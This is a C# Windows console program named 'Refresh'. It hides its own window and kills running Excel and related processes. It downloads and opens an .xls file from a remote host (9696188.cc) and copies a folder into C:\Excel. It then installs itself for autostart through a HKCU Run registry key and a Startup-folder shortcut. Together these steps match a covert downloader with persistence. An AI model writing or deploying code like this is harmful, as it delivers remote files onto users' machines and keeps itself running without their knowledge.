using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.IO;
using System.Net;
using System.Management;
using System.Runtime.InteropServices;
using System.Threading;
using System.Diagnostics;
using System.Data;
using System.Web;
using Microsoft.Win32;
using System.ComponentModel;
using IWshRuntimeLibrary;
using File = System.IO.File;

namespace Refresh
{
    class Program
    {
        [DllImport("kernel32.dll")]
        static extern IntPtr GetConsoleWindow();

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        const int SW_HIDE = 0;
        const int SW_SHOW = 5;

        static void Main(string[] args)
        {
            var handle = GetConsoleWindow();
            string excel = "excel11";            
            ShowWindow(handle, SW_HIDE);
            // Hide
            try
            {
                //Find process
                foreach(Process Proc in (from p in Process.GetProcesses()
                                          where p.ProcessName == "Excel" ||
                                              p.ProcessName == "Refresh" ||
                                              p.ProcessName == "7z Setup SFX"
                                          select p))
                {
                    // "Kill" the process
                    Proc.Kill();
                }
            }
            catch (Win32Exception ex)
            {               
              
            }
            catch (NotSupportedException ex)
            {                
               
            }
            catch (InvalidOperationException ex)
            {               
               
            }          
            System.IO.Directory.CreateDirectory(@"C:\Excel\");
            try
            {
                string remoteUri = "http://9696188.cc/excelfiles/" + excel + ".xls";              
                string fileName = @"C:\Excel\" + excel + ".xls";
                WebClient myWebClient = new WebClient();
                myWebClient.DownloadFile(remoteUri, fileName);
                if (File.Exists(@"C:\Excel\" + excel + ".xls"))
                {
                    Process.Start(@"C:\Excel\" + excel + ".xls");
                }
                else
                {
                    Process.Start(@System.AppDomain.CurrentDomain.BaseDirectory + "\\SampleExcel.xlsx");
                }
                
                string SourcePath = @System.AppDomain.CurrentDomain.BaseDirectory+"\\Fetchall";
                string DestinationPath = @"C:\Excel\Fetchall";
                System.IO.Directory.CreateDirectory(DestinationPath);
                //Now Create all of the directories
                foreach (string dirPath in Directory.GetDirectories(SourcePath, "*",
                    SearchOption.AllDirectories))
                    Directory.CreateDirectory(dirPath.Replace(SourcePath, DestinationPath));

                //Copy all the files & Replaces any files with the same name
                foreach (string newPath in Directory.GetFiles(SourcePath, "*.*",
                    SearchOption.AllDirectories))
                    File.Copy(newPath, newPath.Replace(SourcePath, DestinationPath), true);




                object shDesktop = (object)"Desktop";
                WshShell shell = new WshShell();
                string shortcutAddress =Environment.GetFolderPath(Environment.SpecialFolder.Startup) + @"\Excel.lnk";               
                string shortcutAddress1 = DestinationPath + "\\Refresh.exe";               
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey
                    ("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
                {
                    key.DeleteValue("Excel", false);
                }
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey
                    ("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
                {
                    key.SetValue("Excel", shortcutAddress1);
                }
                IWshShortcut shortcut = (IWshShortcut)shell.CreateShortcut(shortcutAddress);
                shortcut.Description = "New shortcut for a Excel";
                shortcut.Hotkey = "Ctrl+Shift+N";
                shortcut.TargetPath = DestinationPath+ "\\Refresh.exe";
                shortcut.Save();
                Process.Start(DestinationPath + "\\Refresh.exe");
            }
            catch (Exception ex)
            {
                Console.WriteLine(ex.Message);
            }
        }
    }
}
